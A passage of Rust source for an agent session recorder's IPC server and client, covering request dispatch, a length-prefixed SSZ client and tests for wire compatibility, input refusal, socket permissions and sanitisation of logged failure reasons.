        Request::SnapshotWithToolUseId(payload) => IpcCommand::Snapshot {
            snapshot_id: payload.snapshot_id,
            label: String::from_utf8_lossy(&payload.label).into_owned(),
            tool_use_id: Some(String::from_utf8_lossy(&payload.tool_use_id).into_owned()),
            provider_snapshot_id: None,
            reclaimable_bytes: None,
            response_tx,
        },
        Request::SnapshotTaken(payload) => IpcCommand::Snapshot {
            snapshot_id: payload.snapshot_id,
            label: String::from_utf8_lossy(&payload.label).into_owned(),
            tool_use_id: None,
            provider_snapshot_id: Some(
                String::from_utf8_lossy(&payload.provider_snapshot_id).into_owned(),
            )
            .filter(|id| !id.is_empty()),
            reclaimable_bytes: payload.reclaimable_bytes,
            response_tx,
        },
        Request::Activity(awaiting_input) => IpcCommand::Activity {
            awaiting_input,
            response_tx,
        },
        Request::TuiInjection(decision) => IpcCommand::TuiInjection {
            decision,
            response_tx,
        },
        Request::SubAgent(payload) => IpcCommand::SubAgent {
            started: payload.started,
            tool_use_id: String::from_utf8_lossy(&payload.tool_use_id).into_owned(),
            response_tx,
        },
        Request::CacheReport(report) => IpcCommand::CacheReport {
            report,
            response_tx,
        },
        Request::AgentSessionReport(report) => IpcCommand::AgentSessionReport {
            report,
            response_tx,
        },
        Request::LaunchPrompt(payload) => match (
            String::from_utf8(payload.token),
            String::from_utf8(payload.prompt),
        ) {
            (Ok(token), Ok(text)) => IpcCommand::LaunchPrompt {
                token,
                text,
                response_tx,
            },
            // Answered here: the recorder only ever types text.
            _ => {
                return write_response(
                    reader.into_inner(),
                    &Response::error("the launch prompt is not UTF-8".into()),
                )
                .await;
            }
        },
        Request::LaunchPromptAgentStarted(token) => match String::from_utf8(token) {
            Ok(token) => IpcCommand::LaunchPromptAgentStarted { token, response_tx },
            // Answered here: no recorder token is anything but UTF-8.
            Err(_) => {
                return write_response(
                    reader.into_inner(),
                    &Response::error("the launch prompt token is not UTF-8".into()),
                )
                .await;
            }
        },
        Request::SnapshotFailed(reason) => IpcCommand::SnapshotFailed {
            reason: String::from_utf8_lossy(&reason).into_owned(),
            response_tx,
        },
        Request::GateParked(_) | Request::GateDecided(_) => unreachable!("answered above"),
        Request::EnsureDaemon(_) => unreachable!("answered above"),
    };
    command_tx
        .send(command)
        .map_err(|_| io::Error::other("Failed to send command to recorder"))?;

    // Wait for recorder to process snapshot and respond
    let response = response_rx.await.map_err(|_| io::Error::other("Recorder did not respond"))?;
    write_response(reader.into_inner(), &response).await
}

/// The gate report a link frame carries, or `None` for any other request.
#[cfg(unix)]
pub(crate) fn gate_report_of(request: Request) -> Option<GateReport> {
    match request {
        Request::GateParked(payload) => Some(GateReport::Parked {
            gate: String::from_utf8_lossy(&payload.gate).into_owned(),
            request_id: payload.request_id,
            summary: String::from_utf8_lossy(&payload.summary).into_owned(),
        }),
        Request::GateDecided(payload) => Some(GateReport::Decided {
            gate: String::from_utf8_lossy(&payload.gate).into_owned(),
            request_id: payload.request_id,
            outcome: String::from_utf8_lossy(&payload.outcome).into_owned(),
        }),
        _ => None,
    }
}

/// Send one length-prefixed response and flush it.
async fn write_response(mut stream: BoxedIpcStream, response: &Response) -> io::Result<()> {
    let response_bytes = response.as_ssz_bytes();
    let response_len = response_bytes.len() as u32;
    stream.write_all(&response_len.to_le_bytes()).await?;
    stream.write_all(&response_bytes).await?;
    stream.flush().await?;
    debug!("Sent IPC response: success={}", response.is_success());
    Ok(())
}

/// Whether `value` is a blinded brief id: 64 lowercase hex characters.
fn is_brief_id(value: &str) -> bool {
    value.len() == 64 && value.bytes().all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b))
}

/// Send [`Request::EnsureDaemon`] to the recorder at `socket_path` and wait
/// up to `timeout` for its answer, blocking. For a daemon spawner, which runs
/// inside a synchronous spawn hook (`ah_server::daemon_spawn_route`).
#[cfg(unix)]
pub fn request_daemon_spawn_blocking(
    socket_path: &std::path::Path,
    timeout: std::time::Duration,
) -> io::Result<Response> {
    use std::io::{Read, Write};

    let mut stream = std::os::unix::net::UnixStream::connect(socket_path)?;
    stream.set_read_timeout(Some(timeout))?;
    stream.set_write_timeout(Some(timeout))?;
    let request = Request::EnsureDaemon(0).as_ssz_bytes();
    stream.write_all(&(request.len() as u32).to_le_bytes())?;
    stream.write_all(&request)?;
    let mut len = [0u8; 4];
    stream.read_exact(&mut len)?;
    let len = u32::from_le_bytes(len) as usize;
    if len > MAX_REQUEST_BYTES {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            format!("IPC answer of {len} bytes exceeds {MAX_REQUEST_BYTES}"),
        ));
    }
    let mut answer = vec![0u8; len];
    stream.read_exact(&mut answer)?;
    Response::from_ssz_bytes(&answer).map_err(|error| {
        io::Error::new(
            io::ErrorKind::InvalidData,
            format!("undecodable IPC answer: {error:?}"),
        )
    })
}

/// IPC client for sending snapshot notifications
#[derive(Clone, Debug)]
pub struct IpcClient {
    socket_path: PathBuf,
}

impl IpcClient {
    /// Create a new IPC client
    pub fn new(socket_path: PathBuf) -> Self {
        Self { socket_path }
    }

    /// Send a snapshot notification (legacy)
    pub async fn notify_snapshot(&self, snapshot_id: u64, label: String) -> io::Result<Response> {
        self.send_request(Request::snapshot(snapshot_id, label)).await
    }

    /// Report a snapshot the snapshot service took ([`Request::SnapshotTaken`]):
    /// its label, the provider's snapshot id and its reclaimable bytes.
    pub async fn notify_snapshot_taken(
        &self,
        label: String,
        provider_snapshot_id: String,
        reclaimable_bytes: Option<u64>,
    ) -> io::Result<Response> {
        self.send_request(Request::snapshot_taken(
            0,
            label,
            provider_snapshot_id,
            reclaimable_bytes,
        ))
        .await
    }

    /// Report a snapshot that was asked for and not taken
    /// ([`Request::SnapshotFailed`]).
    pub async fn notify_snapshot_failed(&self, reason: &str) -> io::Result<Response> {
        self.send_request(Request::SnapshotFailed(
            snapshot_failure_reason(reason).into_bytes(),
        ))
        .await
    }

    /// Send a native turn-boundary hook without creating a filesystem snapshot.
    pub async fn notify_activity(&self, awaiting_input: bool) -> io::Result<Response> {
        self.send_request(Request::Activity(awaiting_input)).await
    }

    /// Report a sub-agent that started or stopped under the `Agent` call `tool_use_id`.
    pub async fn notify_subagent(&self, started: bool, tool_use_id: &str) -> io::Result<Response> {
        self.send_request(Request::SubAgent(SubAgentPayload {
            started,
            tool_use_id: tool_use_id.as_bytes().to_vec(),
        }))
        .await
    }

    /// Hand the recorder the launch's TUI-injection decision (a serialized
    /// `ah_domain_types::tui_inject::TuiInjectDecision`).
    pub async fn notify_tui_injection(&self, decision: Vec<u8>) -> io::Result<Response> {
        self.send_request(Request::TuiInjection(decision)).await
    }

    /// Hand the recorder the launch prompt to type into the agent once its
    /// first turn has ended ([`Request::LaunchPrompt`]), with the token the
    /// recorder handed this launch. A success answer
    /// means the recorder holds it; the launch then leaves it out of the
    /// agent's first turn.
    pub async fn notify_launch_prompt(&self, token: &str, prompt: &str) -> io::Result<Response> {
        self.send_request(Request::LaunchPrompt(LaunchPromptPayload {
            token: token.as_bytes().to_vec(),
            prompt: prompt.as_bytes().to_vec(),
        }))
        .await
    }

    /// Tell the recorder that held this launch's prompt that the agent is
    /// starting now ([`Request::LaunchPromptAgentStarted`]), with the token
    /// the recorder handed this launch: the prompt's hold bound starts here.
    pub async fn notify_launch_prompt_agent_started(&self, token: &str) -> io::Result<Response> {
        self.send_request(Request::LaunchPromptAgentStarted(token.as_bytes().to_vec()))
            .await
    }

    /// Tell the recorder a deep-research run of its session produced the
    /// brief whose blinded id is `brief_id`
    /// ([`Request::DeepResearchCompleted`]).
    pub async fn notify_deep_research_completed(
        &self,
        provider: ah_rest_api_contract::DeepResearchProvider,
        brief_id: &str,
        completed_at: u64,
    ) -> io::Result<Response> {
        self.send_request(Request::DeepResearchCompleted(
            DeepResearchCompletedPayload {
                provider,
                brief_id: brief_id.as_bytes().to_vec(),
                completed_at,
            },
        ))
        .await
    }

    /// Tell the recorder what the agent reported about its prompt cache
    /// ([`Request::CacheReport`]).
    pub async fn notify_cache_report(
        &self,
        report: ah_rest_api_contract::SessionAgentCacheReportEvent,
    ) -> io::Result<Response> {
        self.send_request(Request::CacheReport(report)).await
    }

    /// Tell the recorder what the agent reported about its own session
    /// ([`Request::AgentSessionReport`]).
    pub async fn notify_agent_session_report(
        &self,
        report: ah_rest_api_contract::SessionAgentSessionReportEvent,
    ) -> io::Result<Response> {
        self.send_request(Request::AgentSessionReport(report)).await
    }

    async fn send_request(&self, request: Request) -> io::Result<Response> {
        let stream = ah_ipc::connect(&self.socket_path).await?;
        let mut reader = BufReader::new(stream);
        let request_bytes = request.as_ssz_bytes();
        let request_len = request_bytes.len() as u32;

        // Send length-prefixed request
        let stream = reader.get_mut();
        stream.write_all(&request_len.to_le_bytes()).await?;
        stream.write_all(&request_bytes).await?;
        stream.flush().await?;

        // Read length-prefixed response
        let mut len_buf = [0u8; 4];
        reader.read_exact(&mut len_buf).await?;
        let response_len = u32::from_le_bytes(len_buf) as usize;

        let mut response_bytes = vec![0u8; response_len];
        reader.read_exact(&mut response_bytes).await?;

        // Decode response
        let response = Response::from_ssz_bytes(&response_bytes).map_err(|e| {
            io::Error::new(
                io::ErrorKind::InvalidData,
                format!("Failed to decode SSZ response: {:?}", e),
            )
        })?;

        Ok(response)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use ssz::{Decode, Encode};

    /// Verifies IPC Request serialization and deserialization via SSZ.
    #[test]
    fn test_request_roundtrip() {
        let req = Request::snapshot(42, "test-checkpoint".to_string());
        let bytes = req.as_ssz_bytes();
        let decoded = Request::from_ssz_bytes(&bytes).unwrap();

        match decoded {
            Request::Snapshot((id, label_bytes)) => {
                assert_eq!(id, 42);
                assert_eq!(String::from_utf8_lossy(&label_bytes), "test-checkpoint");
            }
            other => panic!("Expected Snapshot, got {:?}", other),
        }
    }

    /// Verifies IPC Request handles empty snapshot labels correctly.
    #[test]
    fn test_request_empty_label() {
        let req = Request::snapshot(99, String::new());
        let bytes = req.as_ssz_bytes();
        let decoded = Request::from_ssz_bytes(&bytes).unwrap();

        match decoded {
            Request::Snapshot((id, label_bytes)) => {
                assert_eq!(id, 99);
                assert_eq!(label_bytes.len(), 0);
            }
            other => panic!("Expected Snapshot, got {:?}", other),
        }
    }

    /// Verifies IPC Request with tool_use_id roundtrips correctly.
    #[test]
    fn test_request_with_tool_use_id_roundtrip() {
        let req = Request::snapshot_with_tool_use_id(
            42,
            "post-write".to_string(),
            "toolu_abc123".to_string(),
        );
        let bytes = req.as_ssz_bytes();
        let decoded = Request::from_ssz_bytes(&bytes).unwrap();

        match decoded {
            Request::SnapshotWithToolUseId(payload) => {
                assert_eq!(payload.snapshot_id, 42);
                assert_eq!(String::from_utf8_lossy(&payload.label), "post-write");
                assert_eq!(
                    String::from_utf8_lossy(&payload.tool_use_id),
                    "toolu_abc123"
                );
            }
            other => panic!("Expected SnapshotWithToolUseId, got {:?}", other),
        }
    }

    /// A cache report request round-trips and comes after every earlier
    /// variant; only a report that says something new counts as a change.
    #[test]
    fn test_cache_report_round_trips_is_appended_and_only_a_change_counts() {
        let report = ah_rest_api_contract::SessionAgentCacheReportEvent {
            warm: true,
            ttl_secs: Some(300),
            expires_at: Some(1_800_000_300),
            recache_tokens_if_cold: Some(30_000),
            timestamp: 1_800_000_000_000,
        };
        let request = Request::CacheReport(report.clone());
        let bytes = request.as_ssz_bytes();
        assert_eq!(Request::from_ssz_bytes(&bytes).unwrap(), request);
        let subagent = Request::SubAgent(SubAgentPayload {
            started: true,
            tool_use_id: Vec::new(),
        });
        assert!(
            bytes[0] > subagent.as_ssz_bytes()[0],
            "the new variant is appended after SubAgent"
        );

        assert!(
            cache_report_changed(None, &report),
            "the first report is a change"
        );
        let later = ah_rest_api_contract::SessionAgentCacheReportEvent {
            timestamp: report.timestamp + 5_000,
            ..report.clone()
        };
        assert!(
            !cache_report_changed(Some(&report), &later),
            "the same report made later is a repeat"
        );
        for changed in [
            ah_rest_api_contract::SessionAgentCacheReportEvent {
                warm: false,
                ..later.clone()
            },
            ah_rest_api_contract::SessionAgentCacheReportEvent {
                ttl_secs: Some(3_600),
                ..later.clone()
            },
            ah_rest_api_contract::SessionAgentCacheReportEvent {
                expires_at: Some(1_800_000_400),
                ..later.clone()
            },
            ah_rest_api_contract::SessionAgentCacheReportEvent {
                recache_tokens_if_cold: None,
                ..later.clone()
            },
        ] {
            assert!(cache_report_changed(Some(&report), &changed), "{changed:?}");
        }
    }

    /// A snapshot failure is appended after every earlier request, and a
    /// recorder that predates it cannot decode it: the selector is out of its
    /// range, which is an error, not another request.
    #[test]
    fn a_snapshot_failure_is_appended_after_every_earlier_request() {
        let request = Request::SnapshotFailed(b"no route".to_vec());
        let bytes = request.as_ssz_bytes();
        assert_eq!(bytes[0], 14);
        assert_eq!(
            Request::LaunchPromptAgentStarted(Vec::new()).as_ssz_bytes()[0],
            13
        );
        assert_eq!(Request::from_ssz_bytes(&bytes).unwrap(), request);
        let unknown = [&[15u8][..], b"no route"].concat();
        assert!(Request::from_ssz_bytes(&unknown).is_err());
    }

    /// A request the recorder does not know is closed unanswered, and the
    /// recorder goes on answering the next one.
    #[tokio::test]
    async fn an_unknown_request_is_dropped_and_the_recorder_goes_on() {
        let dir = tempfile::tempdir().expect("create tempdir");
        let socket_path = dir.path().join("recorder.sock");
        let (server, mut commands) = IpcServer::start(
            IpcServerConfig {
                socket_path: socket_path.clone(),
                daemon_spawner: None,
            },
            Arc::new(AtomicU64::new(0)),
        )
        .await
        .expect("start ipc server");

        let mut stream = ah_ipc::connect(&socket_path).await.expect("connect");
        stream.write_all(&2u32.to_le_bytes()).await.expect("length");
        stream.write_all(&[15, b'x']).await.expect("request");
        stream.flush().await.expect("flush");
        let mut answer = Vec::new();
        stream.read_to_end(&mut answer).await.expect("the end");
        assert!(answer.is_empty(), "{answer:?}");

        let recorder = tokio::spawn(async move {
            match commands.recv().await {
                Some(IpcCommand::SnapshotFailed {
                    reason,
                    response_tx,
                }) => {
                    let _ = response_tx.send(Response::success(0, 0, 0));
                    reason
                }
                other => panic!("expected the snapshot failure, got {other:?}"),
            }
        });
        let response = IpcClient::new(socket_path)
            .notify_snapshot_failed("no\nroute")
            .await
            .expect("send");
        assert!(response.is_success(), "{response:?}");
        assert_eq!(recorder.await.expect("recorder task"), "no route");
        server.shutdown().await;
    }

    /// The reason in the session's log is one bounded line without control or
    /// invisible characters, and cleaning it twice is cleaning it once.
    #[test]
    fn a_snapshot_failure_reason_is_one_bounded_clean_line() {
        assert_eq!(
            snapshot_failure_reason("\x1b[31mno\r\n\troute\u{202E} to C:\\pool\0\n"),
            "[31mno route to C:\\pool"
        );
        assert_eq!(snapshot_failure_reason(" \n\x07"), "no reason given");
        let named = snapshot_failure_reason(
            "p/d@ah-retained-snapshot-0a1b-2c: http://h/zfs-retained-snapshot-0a1b-2c/allocated",
        );
        assert_eq!(
            named,
            "p/d@ah-retained-snapshot-*: http://h/zfs-retained-snapshot-*/allocated"
        );
        assert_eq!(snapshot_failure_reason(&named), named);
        let exact = "x".repeat(SNAPSHOT_FAILURE_REASON_MAX_BYTES - '…'.len_utf8());
        assert_eq!(snapshot_failure_reason(&exact), exact);
        for long in ["x".repeat(9_000), "é ".repeat(9_000), "📷".repeat(9_000)] {
            let cut = snapshot_failure_reason(&long);
            assert!(
                cut.len() <= SNAPSHOT_FAILURE_REASON_MAX_BYTES,
                "{}",
                cut.len()
            );
            assert!(cut.ends_with('…'), "the cut is marked: {cut}");
            assert_eq!(snapshot_failure_reason(&cut), cut);
        }
    }

    /// One warning per distinct reason, compared as it is recorded, and a
    /// bounded number of them.
    #[test]
    fn a_recording_holds_each_snapshot_failure_once_and_a_bounded_number() {
        let mut failures = SnapshotFailures::default();
        let Some(ah_rest_api_contract::SessionEvent::Log(log)) = failures.warning("no\nroute", 42)
        else {
            panic!("a new failure is a warning");
        };
        assert_eq!(log.level, ah_rest_api_contract::SessionLogLevel::Warn);
        assert_eq!(log.timestamp, 42);
        assert_eq!(
            String::from_utf8(log.message).unwrap(),
            "filesystem snapshot failed: no route"
        );
        assert!(failures.warning("no route", 43).is_none(), "a repeat");
        let mut attempts = SnapshotFailures::default();
        let Some(ah_rest_api_contract::SessionEvent::Log(log)) =
            attempts.warning("p@retained-snapshot-1a: busy", 43)
        else {
            panic!("a new failure is a warning");
        };
        assert_eq!(
            String::from_utf8(log.message).unwrap(),
            "filesystem snapshot failed: p@retained-snapshot-*: busy",
            "the session's log does not hold the operation id"
        );
        assert!(
            attempts.warning("p@retained-snapshot-2b: busy", 43).is_none(),
            "a repeat but for the operation id"
        );
        for attempt in 1..SNAPSHOT_FAILURES_PER_RECORDING {
            let reason = format!("attempt {attempt}");
            assert!(failures.warning(&reason, 44).is_some(), "{reason}");
        }
        assert!(failures.warning("one more", 45).is_none(), "the bound");
    }

    /// A sub-agent request round-trips, and the variants before it keep their
    /// union selectors: an older recorder reads the same selector for `Activity`
    /// and refuses only the new variant, so a mixed build loses no turn boundary.
    #[test]
    fn test_subagent_request_roundtrip_and_selectors_are_stable() {
        let started = Request::SubAgent(SubAgentPayload {
            started: true,
            tool_use_id: b"call_a97e".to_vec(),
        });
        let bytes = started.as_ssz_bytes();
        assert_eq!(Request::from_ssz_bytes(&bytes).unwrap(), started);

        assert_eq!(
            Request::Activity(true).as_ssz_bytes()[0],
            Request::Activity(false).as_ssz_bytes()[0],
            "the selector names the variant, not its payload"
        );
        assert!(
            bytes[0] > Request::EnsureDaemon(0).as_ssz_bytes()[0],
            "the new variant is appended after EnsureDaemon"
        );
    }

    /// Verifies successful IPC Response preserves snapshot metadata.
    #[test]
    fn test_response_success() {
        let resp = Response::success(42, 1000, 123456789);
        let bytes = resp.as_ssz_bytes();
        let decoded = Response::from_ssz_bytes(&bytes).unwrap();

        assert!(decoded.is_success());
        assert_eq!(decoded.snapshot_id(), Some(42));
        assert_eq!(decoded.anchor_byte(), Some(1000));
        assert_eq!(decoded.ts_ns(), Some(123456789));
    }

    /// Verifies error IPC Response preserves error message.
    #[test]
    fn test_response_error() {
        let resp = Response::error("test error".to_string());
        let bytes = resp.as_ssz_bytes();
        let decoded = Response::from_ssz_bytes(&bytes).unwrap();

        assert!(!decoded.is_success());
        assert_eq!(decoded.error_message(), Some("test error".to_string()));
    }

    /// Recorder IPC sockets accept snapshot notifications that mutate the
    /// active .ahr recording. The bound socket file must be owner-only
    /// (0600) and its parent directory must be owner-only (0700) so a
    /// sibling local user cannot connect, even when the process is
    /// configured with a permissive umask or its caller created the
    /// parent directory with default permissions.
    #[cfg(unix)]
    #[test]
    fn ipc_socket_is_owner_only_even_with_permissive_umask() {
        // Under a permissive umask any missing hardening yields a
        // world-accessible socket.
        crate::permissive_umask_test::run_under_permissive_umask(
            "ipc::tests::ipc_socket_is_owner_only_even_with_permissive_umask",
            || {
                tokio::runtime::Builder::new_current_thread()
                    .enable_all()
                    .build()
                    .expect("build tokio runtime")
                    .block_on(ipc_socket_is_owner_only_under_the_current_umask());
            },
        );
    }

    #[cfg(unix)]
    async fn ipc_socket_is_owner_only_under_the_current_umask() {
        use std::os::unix::fs::PermissionsExt;

        let tmp_dir = tempfile::tempdir().expect("create tempdir");
        let socket_dir = tmp_dir.path().join("recorder-ipc");
        std::fs::create_dir(&socket_dir).expect("create socket dir");
        std::fs::set_permissions(&socket_dir, std::fs::Permissions::from_mode(0o777))
            .expect("force permissive parent dir");
        let socket_path = socket_dir.join("recorder.sock");

        let current_byte_offset = Arc::new(AtomicU64::new(0));
        let config = IpcServerConfig {
            socket_path: socket_path.clone(),
            daemon_spawner: None,
        };
        let (server, _rx) =
            IpcServer::start(config, current_byte_offset).await.expect("start ipc server");

        let socket_mode = std::fs::symlink_metadata(&socket_path)
            .expect("socket metadata")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(
            socket_mode, 0o600,
            "recorder IPC socket must be owner-only; got {:o}",
            socket_mode
        );

        let parent_mode = std::fs::symlink_metadata(&socket_dir)
            .expect("parent dir metadata")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(
            parent_mode, 0o700,
            "recorder IPC socket parent must be owner-only; got {:o}",
            parent_mode
        );

        // Demonstrate that without owner-only bits, an unprivileged sibling
        // could have connected and replayed a forged snapshot notification.
        // With the socket at 0o600 only the owning UID can open it. Run the
        // negative check by attempting to open it via the same UID (which
        // should succeed) and then asserting other-perm bits are clear.
        assert_eq!(
            socket_mode & 0o077,
            0,
            "no group/other bits allowed on recorder IPC socket"
        );

        server.shutdown().await;
    }

    /// A snapshot-service notification carries the provider's snapshot id
    /// and the reclaimable bytes over the real socket to the recorder, in a
    /// variant appended after every existing one; a legacy `Snapshot` (what an
    /// older sender writes) still parses and arrives without them.
    #[tokio::test]
    async fn snapshot_taken_carries_usage_and_legacy_snapshots_still_parse() {
        let tmp_dir = tempfile::tempdir().expect("create tempdir");
        let socket_path = tmp_dir.path().join("recorder.sock");
        let (server, mut commands) = IpcServer::start(
            IpcServerConfig {
                socket_path: socket_path.clone(),
                daemon_spawner: None,
            },
            Arc::new(AtomicU64::new(0)),
        )
        .await
        .expect("start ipc server");

        let recorder = tokio::spawn(async move {
            let mut received = Vec::new();
            for _ in 0..2 {
                match commands.recv().await {
                    Some(IpcCommand::Snapshot {
                        snapshot_id,
                        label,
                        tool_use_id,
                        provider_snapshot_id,
                        reclaimable_bytes,
                        response_tx,
                    }) => {
                        let _ = response_tx.send(Response::success(snapshot_id, 1, 2));
                        received.push((
                            snapshot_id,
                            label,
                            tool_use_id,
                            provider_snapshot_id,
                            reclaimable_bytes,
                        ));
                    }
                    other => panic!("expected a snapshot command, got {other:?}"),
                }
            }
            received
        });

        let client = IpcClient::new(socket_path);
        let response = client
            .notify_snapshot_taken("post-tool".into(), "ah-snap-7".into(), Some(8192))
            .await
            .expect("send the usage notification");
        assert!(response.is_success(), "{response:?}");
        let response = client
            .notify_snapshot(0, "legacy".into())
            .await
            .expect("send the legacy notification");
        assert!(response.is_success(), "{response:?}");
        assert_eq!(
            recorder.await.expect("recorder task"),
            vec![
                (
                    0,
                    "post-tool".to_string(),
                    None,
                    Some("ah-snap-7".to_string()),
                    Some(8192)
                ),
                (0, "legacy".to_string(), None, None, None),
            ]
        );

        // Wire compatibility: appended after the last earlier variant, and
        // the reclaimable bytes round-trip absent as well as present.
        let cache_report =
            Request::CacheReport(ah_rest_api_contract::SessionAgentCacheReportEvent {
                warm: false,
                ttl_secs: None,
                expires_at: None,
                recache_tokens_if_cold: None,
                timestamp: 0,
            });
        for reclaimable in [None, Some(0), Some(u64::MAX)] {
            let request = Request::snapshot_taken(0, "l".into(), "p".into(), reclaimable);
            let bytes = request.as_ssz_bytes();
            assert!(bytes[0] > cache_report.as_ssz_bytes()[0], "appended last");
            assert_eq!(Request::from_ssz_bytes(&bytes).unwrap(), request);
        }
        // A frame assembled the way an older sender writes `Snapshot`
        // (selector 0, then the (id, label) tuple) still decodes.
        let mut legacy = vec![0u8];
        legacy.extend_from_slice(&(7u64, b"old".to_vec()).as_ssz_bytes());
        assert_eq!(
            Request::from_ssz_bytes(&legacy).unwrap(),
            Request::snapshot(7, "old".into())
        );

        server.shutdown().await;
    }

    /// The deep-research notification travels the real socket: the recorder
    /// receives the provider, the blinded brief id and the completion time,
    /// and its answer reaches the sender. A brief id that is not a blinded
    /// digest (here, brief text) is refused by the server before the
    /// recorder sees it, so it can never be recorded.
    #[tokio::test]
    async fn deep_research_completed_reaches_the_recorder_and_refuses_unblinded_ids() {
        use ah_rest_api_contract::DeepResearchProvider;

        let tmp_dir = tempfile::tempdir().expect("create tempdir");
        let socket_path = tmp_dir.path().join("recorder.sock");
        let (server, mut commands) = IpcServer::start(
            IpcServerConfig {
                socket_path: socket_path.clone(),
                daemon_spawner: None,
            },
            Arc::new(AtomicU64::new(0)),
        )
        .await
        .expect("start ipc server");
        let brief_id = "ab".repeat(32);

        let recorder = tokio::spawn(async move {
            match commands.recv().await {
                Some(IpcCommand::DeepResearchCompleted {
                    provider,
                    brief_id,
                    completed_at,
                    response_tx,
                }) => {
                    let _ = response_tx.send(Response::success(0, 7, 9));
                    (provider, brief_id, completed_at, commands)
                }
                other => panic!("expected a deep-research command, got {other:?}"),
            }
        });

        let client = IpcClient::new(socket_path);
        let response = client
            .notify_deep_research_completed(
                DeepResearchProvider::GeminiDeepResearch,
                &brief_id,
                1_700_000_000,
            )
            .await
            .expect("send");
        assert!(response.is_success(), "{response:?}");
        let (provider, received, completed_at, mut commands) =
            recorder.await.expect("recorder task");
        assert_eq!(provider, DeepResearchProvider::GeminiDeepResearch);
        assert_eq!(received, brief_id);
        assert_eq!(completed_at, 1_700_000_000);

        let refused = client
            .notify_deep_research_completed(
                DeepResearchProvider::Other,
                "Findings: the private roadmap",
                1,
            )
            .await
            .expect("send");
        assert!(
            refused.error_message().is_some_and(|m| m.contains("brief_id")),
            "an unblinded brief id is refused: {refused:?}"
        );

        // The refusal was answered before any command was queued.
        assert!(
            commands.try_recv().is_err(),
            "the refused notification never reached the recorder"
        );
        server.shutdown().await;
    }

    /// The new variant is appended: every earlier request keeps its SSZ
    /// union selector, so a recorder built before it still decodes them.
    #[test]
    fn deep_research_completed_is_appended_after_every_earlier_request() {
        assert_eq!(Request::snapshot(1, String::new()).as_ssz_bytes()[0], 0);
        assert_eq!(Request::Activity(true).as_ssz_bytes()[0], 2);
        assert_eq!(Request::TuiInjection(Vec::new()).as_ssz_bytes()[0], 3);
        assert_eq!(Request::EnsureDaemon(0).as_ssz_bytes()[0], 4);
        let request = Request::DeepResearchCompleted(DeepResearchCompletedPayload {
            provider: ah_rest_api_contract::DeepResearchProvider::ChatgptPro,
            brief_id: "0".repeat(64).into_bytes(),
            completed_at: 5,
        });
        let bytes = request.as_ssz_bytes();
        assert_eq!(bytes[0], 5);
        assert_eq!(Request::from_ssz_bytes(&bytes).expect("decode"), request);
    }

    /// The launch prompt (`specs/Configuration.md` § "The launch prompt of
    /// an `assembly` launch") reaches the recorder with the token the sender
    /// presented, for the recorder to check, and the recorder's answer
    /// reaches the sender. A prompt that is not UTF-8 is refused before the
    /// recorder sees it. The variant is appended after every earlier one.
    #[tokio::test]
    async fn a_launch_prompt_reaches_the_recorder_with_its_token() {
        let request = Request::LaunchPrompt(LaunchPromptPayload {
            token: b"t".to_vec(),
            prompt: b"/review src/lib.rs".to_vec(),
        });
        let bytes = request.as_ssz_bytes();
        assert_eq!(Request::from_ssz_bytes(&bytes).expect("decode"), request);
        let gate_decided = Request::GateDecided(GateDecidedPayload {
            gate: Vec::new(),
            request_id: 0,
            outcome: Vec::new(),
        });
        assert_eq!(
            bytes[0],
            gate_decided.as_ssz_bytes()[0] + 1,
            "appended last"
        );

        let tmp_dir = tempfile::tempdir().expect("create tempdir");
        let socket_path = tmp_dir.path().join("recorder.sock");
        let (server, mut commands) = IpcServer::start(
            IpcServerConfig {
                socket_path: socket_path.clone(),
                daemon_spawner: None,
            },
            Arc::new(AtomicU64::new(0)),
        )
        .await
        .expect("start ipc server");
        let recorder = tokio::spawn(async move {
            match commands.recv().await {
                Some(IpcCommand::LaunchPrompt {
                    token,
                    text,
                    response_tx,
                }) => {
                    let _ = response_tx.send(Response::error("held".into()));
                    (token, text, commands)
                }
                other => panic!("expected a launch prompt, got {other:?}"),
            }
        });
        let client = IpcClient::new(socket_path.clone());
        let response = client
            .notify_launch_prompt("token-1", "/review src/lib.rs")
            .await
            .expect("send");
        assert_eq!(response.error_message().as_deref(), Some("held"));
        let (token, text, mut commands) = recorder.await.expect("recorder task");
        assert_eq!(token, "token-1");
        assert_eq!(text, "/review src/lib.rs");

        let refused = client
            .send_request(Request::LaunchPrompt(LaunchPromptPayload {
                token: b"token-1".to_vec(),
                prompt: vec![0xff, 0xfe],
            }))
            .await
            .expect("send");
        assert!(
            refused.error_message().is_some_and(|m| m.contains("UTF-8")),
            "{refused:?}"
        );
        assert!(
            commands.try_recv().is_err(),
            "the refused prompt never reached the recorder"
        );
        server.shutdown().await;
    }

    /// The launch's report that it is starting the agent (the start of the
    /// launch prompt's hold, `specs/Configuration.md` § "The launch prompt of
    /// an `assembly` launch") reaches the recorder with the token the sender
    /// presented, and the recorder's answer reaches the sender; a token that
    /// is not UTF-8 is refused before the recorder sees it. The variant is
    /// appended after every earlier one.
    #[tokio::test]
    async fn the_agents_start_reaches_the_recorder_with_its_token() {
        let request = Request::LaunchPromptAgentStarted(b"t".to_vec());
        let bytes = request.as_ssz_bytes();
        assert_eq!(Request::from_ssz_bytes(&bytes).expect("decode"), request);
        let launch_prompt = Request::LaunchPrompt(LaunchPromptPayload {
            token: Vec::new(),
            prompt: Vec::new(),
        });
        assert_eq!(
            bytes[0],
            launch_prompt.as_ssz_bytes()[0] + 1,
            "appended last"
        );

        let tmp_dir = tempfile::tempdir().expect("create tempdir");
        let socket_path = tmp_dir.path().join("recorder.sock");
        let (server, mut commands) = IpcServer::start(
            IpcServerConfig {
                socket_path: socket_path.clone(),
                daemon_spawner: None,
            },
            Arc::new(AtomicU64::new(0)),
        )
        .await
        .expect("start ipc server");
        let recorder = tokio::spawn(async move {
            match commands.recv().await {
                Some(IpcCommand::LaunchPromptAgentStarted { token, response_tx }) => {
                    let _ = response_tx.send(Response::error("armed".into()));
                    (token, commands)
                }
                other => panic!("expected the agent's start, got {other:?}"),
            }
        });
        let client = IpcClient::new(socket_path.clone());
        let response = client.notify_launch_prompt_agent_started("token-1").await.expect("send");
        assert_eq!(response.error_message().as_deref(), Some("armed"));
        let (token, mut commands) = recorder.await.expect("recorder task");
        assert_eq!(token, "token-1");

        let refused = client
            .send_request(Request::LaunchPromptAgentStarted(vec![0xff, 0xfe]))
            .await
            .expect("send");
        assert!(
            refused.error_message().is_some_and(|m| m.contains("UTF-8")),
